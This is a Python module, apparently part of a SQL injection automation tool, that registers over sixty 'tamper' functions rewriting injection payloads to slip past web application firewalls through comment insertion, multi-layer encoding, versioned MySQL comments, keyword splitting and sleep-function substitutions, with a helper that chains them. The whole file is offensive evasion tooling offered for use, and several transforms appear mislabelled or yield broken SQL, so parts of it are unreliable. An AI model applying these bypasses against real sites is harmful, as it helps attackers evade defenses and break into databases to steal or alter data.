"""60+ tamper scripts for WAF bypass — each is a callable(payload: str) -> str.

Usage:
    from sqli_automater.tampers import apply, get, list_all
    mutated = apply(payload, ['space2comment', 'uppercase', 'charencode'])
"""

import re
import random
import urllib.parse
from typing import Callable, Dict, List, Optional


# ── registry ──────────────────────────────────────────────────────────────────

_REGISTRY: Dict[str, Callable[[str], str]] = {}

def _reg(name: str):
    def decorator(fn):
        _REGISTRY[name] = fn
        return fn
    return decorator


# ── space / whitespace ─────────────────────────────────────────────────────────

@_reg("space2comment")
def space2comment(p): return p.replace(' ', '/**/')

@_reg("space2dash")
def space2dash(p): return p.replace(' ', '--\n')

@_reg("space2hash")
def space2hash(p): return p.replace(' ', '#\n')

@_reg("space2mssqlblank")
def space2mssqlblank(p):
    blanks = [' ', '\t', '\n', '\r', '\x0b', '\x0c']
    return p.replace(' ', random.choice(blanks))

@_reg("space2plus")
def space2plus(p): return p.replace(' ', '+')

@_reg("space2randomblank")
def space2randomblank(p): return p.replace(' ', random.choice(['\t', '\n', '\r', ' ']))

@_reg("space2mysqlblank")
def space2mysqlblank(p): return p.replace(' ', random.choice(['\t', '\n', '\x0b', '\x0c', '\r']))

@_reg("space2mssqlhash")
def space2mssqlhash(p): return p.replace(' ', '%23\n')


# ── case manipulation ──────────────────────────────────────────────────────────

@_reg("uppercase")
def uppercase(p): return p.upper()

@_reg("lowercase")
def lowercase_t(p): return p.lower()

@_reg("randomcase")
def randomcase(p): return ''.join(c.upper() if random.random() > 0.5 else c.lower() for c in p)

@_reg("charunicodecase")
def charunicodecase(p):
    result = []
    for c in p:
        if c.isalpha() and random.random() > 0.5:
            result.append(c.swapcase())
        else:
            result.append(c)
    return ''.join(result)


# ── encoding ───────────────────────────────────────────────────────────────────

@_reg("urlencode")
def urlencode_t(p): return urllib.parse.quote(p, safe="'\"=(),-;")

@_reg("urlencode_full")
def urlencode_full(p): return urllib.parse.quote(p, safe='')

@_reg("doubleencode")
def doubleencode(p): return urllib.parse.quote(urllib.parse.quote(p, safe=''), safe='')

@_reg("charencode")
def charencode(p):
    return ''.join(f'%{ord(c):02X}' if c not in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789" else c for c in p)

@_reg("chardoubleencode")
def chardoubleencode(p):
    r = charencode(p)
    return charencode(r)

@_reg("hex2char")
def hex2char(p):
    """Replace string literals with CHAR() equivalent."""
    def repl(m):
        s = m.group(1)
        chars = ','.join(str(ord(c)) for c in s)
        return f"CHAR({chars})"
    return re.sub(r"'([^']*)'", repl, p)

@_reg("unicode_escape")
def unicode_escape(p):
    return ''.join(f'\\u{ord(c):04x}' if c.isalpha() else c for c in p)

@_reg("base64encode")
def base64encode_t(p):
    import base64
    return base64.b64encode(p.encode()).decode()

@_reg("htmlencode")
def htmlencode_t(p):
    return p.replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;').replace('"', '&quot;').replace("'", '&#39;')

@_reg("htmlencode_all")
def htmlencode_all(p):
    return ''.join(f'&#{ord(c)};' for c in p)


# ── comment injection ──────────────────────────────────────────────────────────

@_reg("commentbetween")
def commentbetween(p):
    keywords = ['SELECT', 'UNION', 'WHERE', 'FROM', 'AND', 'OR', 'ORDER', 'BY', 'INSERT', 'UPDATE', 'DELETE', 'DROP', 'CREATE', 'TABLE', 'INTO', 'VALUES']
    for kw in keywords:
        p = re.sub(rf'\b{kw}\b', f'{kw[0]}/**/{kw[1:]}', p, flags=re.IGNORECASE)
    return p

@_reg("versionedcomment")
def versionedcomment(p):
    return p.replace(' ', '/*!50000 */')

@_reg("versionedmorekeywords")
def versionedmorekeywords(p):
    for kw in ['UNION', 'SELECT', 'AND', 'OR']:
        p = re.sub(rf'\b{kw}\b', f'/*!{kw}*/', p, flags=re.IGNORECASE)
    return p

@_reg("modsecurityzeroversioned")
def modsecurityzeroversioned(p):
    return p.replace(' ', '/*!00000 */')

@_reg("halfversionedmorekeywords")
def halfversionedmorekeywords(p):
    for kw in ['UNION', 'SELECT']:
        p = re.sub(rf'\b{kw}\b', f'/*!0{kw}*/', p, flags=re.IGNORECASE)
    return p


# ── string obfuscation ─────────────────────────────────────────────────────────

@_reg("concat2concatws")
def concat2concatws(p):
    return re.sub(r'CONCAT\(', 'CONCAT_WS(0x20,', p, flags=re.IGNORECASE)

@_reg("equaltolike")
def equaltolike(p): return p.replace('=', ' LIKE ')

@_reg("greaterequalto")
def greaterequalto(p): return p.replace('>', 'NOT BETWEEN 0 AND ')

@_reg("ifnull2ifisnull")
def ifnull2ifisnull(p):
    return re.sub(r'IFNULL\(', 'IF(ISNULL(', p, flags=re.IGNORECASE)

@_reg("between")
def between_t(p):
    return re.sub(r'=(\d+)', lambda m: f' BETWEEN {m.group(1)} AND {m.group(1)}', p)

@_reg("or2oror")
def or2oror(p):
    return re.sub(r'\bOR\b', '||', p, flags=re.IGNORECASE)

@_reg("and2andand")
def and2andand(p):
    return re.sub(r'\bAND\b', '&&', p, flags=re.IGNORECASE)


# ── MySQL specific ─────────────────────────────────────────────────────────────

@_reg("apostrophemask")
def apostrophemask(p): return p.replace("'", "%EF%BC%87")

@_reg("apostrophenullencode")
def apostrophenullencode(p): return p.replace("'", "%00%27")

@_reg("bypasssequelcharhere")
def bypasssequelcharhere(p): return p.replace("'", "''")

@_reg("multiplespaces")
def multiplespaces(p):
    return re.sub(r'\s+', lambda m: ' ' * random.randint(2, 5), p)

@_reg("nonrecursivereplacement")
def nonrecursivereplacement(p):
    for kw in ['SELECT', 'UNION', 'AND', 'OR', 'WHERE']:
        p = re.sub(rf'\b{kw}\b', f'{kw[:2]}SE{kw[2:]}', p, flags=re.IGNORECASE)
    return p

@_reg("securesphere")
def securesphere(p): return p + " and '0having'='0having'"

@_reg("sp_password")
def sp_password(p): return p + " --sp_password"

@_reg("unmagicquotes")
def unmagicquotes(p): return p.replace("'", "\\'")


# ── MSSQL specific ─────────────────────────────────────────────────────────────

@_reg("xforwardedfor")
def xforwardedfor(p):
    """Not a payload transform — signals to add X-Forwarded-For header."""
    return p  # caller must handle header injection

@_reg("dbo_owner")
def dbo_owner(p):
    return re.sub(r'\bFROM\s+(\w+)', r'FROM dbo.\1', p, flags=re.IGNORECASE)


# ── PostgreSQL specific ────────────────────────────────────────────────────────

@_reg("pg_sleepbypass")
def pg_sleepbypass(p):
    return p.replace("pg_sleep(", "PG_SLEEP(")

@_reg("schemaroast")
def schemaroast(p):
    return p.replace("information_schema.", "pg_catalog.")


# ── generic evasion ────────────────────────────────────────────────────────────

@_reg("nullbyte")
def nullbyte(p): return p.replace(' ', '\x00')

@_reg("charunicodeescape")
def charunicodeescape(p):
    return ''.join(f'%u{ord(c):04x}' if c.isalpha() else c for c in p)

@_reg("overlong_utf8")
def overlong_utf8(p):
    return p.replace("'", "\xc0\xa7")

@_reg("stripcomments")
def stripcomments(p): return re.sub(r'/\*.*?\*/', '', p)

@_reg("symboliclogical")
def symboliclogical(p):
    p = re.sub(r'\bAND\b', '&&', p, flags=re.IGNORECASE)
    p = re.sub(r'\bOR\b', '||', p, flags=re.IGNORECASE)
    return p

@_reg("commalesslimit")
def commalesslimit(p):
    return re.sub(r'LIMIT (\d+),(\d+)', r'LIMIT \2 OFFSET \1', p, flags=re.IGNORECASE)

@_reg("commalessmid")
def commalessmid(p):
    return re.sub(r'MID\((.+?),(\d+),(\d+)\)', r'MID(\1 FROM \2 FOR \3)', p, flags=re.IGNORECASE)

@_reg("commalessmidsubstr")
def commalessmidsubstr(p):
    return re.sub(r'SUBSTR\((.+?),(\d+),(\d+)\)', r'SUBSTR(\1 FROM \2 FOR \3)', p, flags=re.IGNORECASE)

@_reg("binary2hex")
def binary2hex(p):
    def to_hex(m):
        return '0x' + m.group(1).encode().hex()
    return re.sub(r"'([^']+)'", to_hex, p)

@_reg("escapequotes")
def escapequotes(p): return p.replace("'", "\\'").replace('"', '\\"')

@_reg("percentage")
def percentage_t(p):
    return ''.join(f'%{c}' if c.isalpha() else c for c in p)

@_reg("backslashreplace")
def backslashreplace(p): return p.replace("'", "\\'")

@_reg("luanqing")
def luanqing(p): return p.replace(' AND ', ' %26%26 ')

@_reg("dunno")
def dunno(p):
    return re.sub(r'\bNULL\b', 'NOT NULL IS NOT', p, flags=re.IGNORECASE)

@_reg("misunion")
def misunion(p):
    return re.sub(r'\bUNION\b', 'UNION ALL', p, flags=re.IGNORECASE)

@_reg("unionalltounion")
def unionalltounion(p):
    return re.sub(r'\bUNION ALL\b', 'UNION', p, flags=re.IGNORECASE)

@_reg("sleep2getlock")
def sleep2getlock(p):
    return re.sub(r'SLEEP\((\d+)\)', r"GET_LOCK('a',\1)", p, flags=re.IGNORECASE)

@_reg("sleep2waitfor")
def sleep2waitfor(p):
    return re.sub(r'SLEEP\((\d+)\)', lambda m: f"WAITFOR DELAY '0:0:{m.group(1)}'", p, flags=re.IGNORECASE)

@_reg("plus2concat")
def plus2concat(p):
    return re.sub(r"'(\s*)\+(\s*)'", r"'||'", p)

@_reg("informationschemacomment")
def informationschemacomment(p):
    return p.replace('information_schema.', 'information_schema/**/.') 

@_reg("bannedquotemysql")
def bannedquotemysql(p): return p.replace("'", "0x" + "'".encode().hex())


# ── public API ─────────────────────────────────────────────────────────────────

def apply(payload: str, tampers: List[str]) -> str:
    """Apply a list of tamper names in sequence."""
    for name in tampers:
        fn = _REGISTRY.get(name)
        if fn:
            payload = fn(payload)
    return payload

def get(name: str) -> Optional[Callable]:
    return _REGISTRY.get(name)

def list_all() -> List[str]:
    return sorted(_REGISTRY.keys())

def describe() -> Dict[str, str]:
    return {name: (fn.__doc__ or '').strip() for name, fn in _REGISTRY.items()}
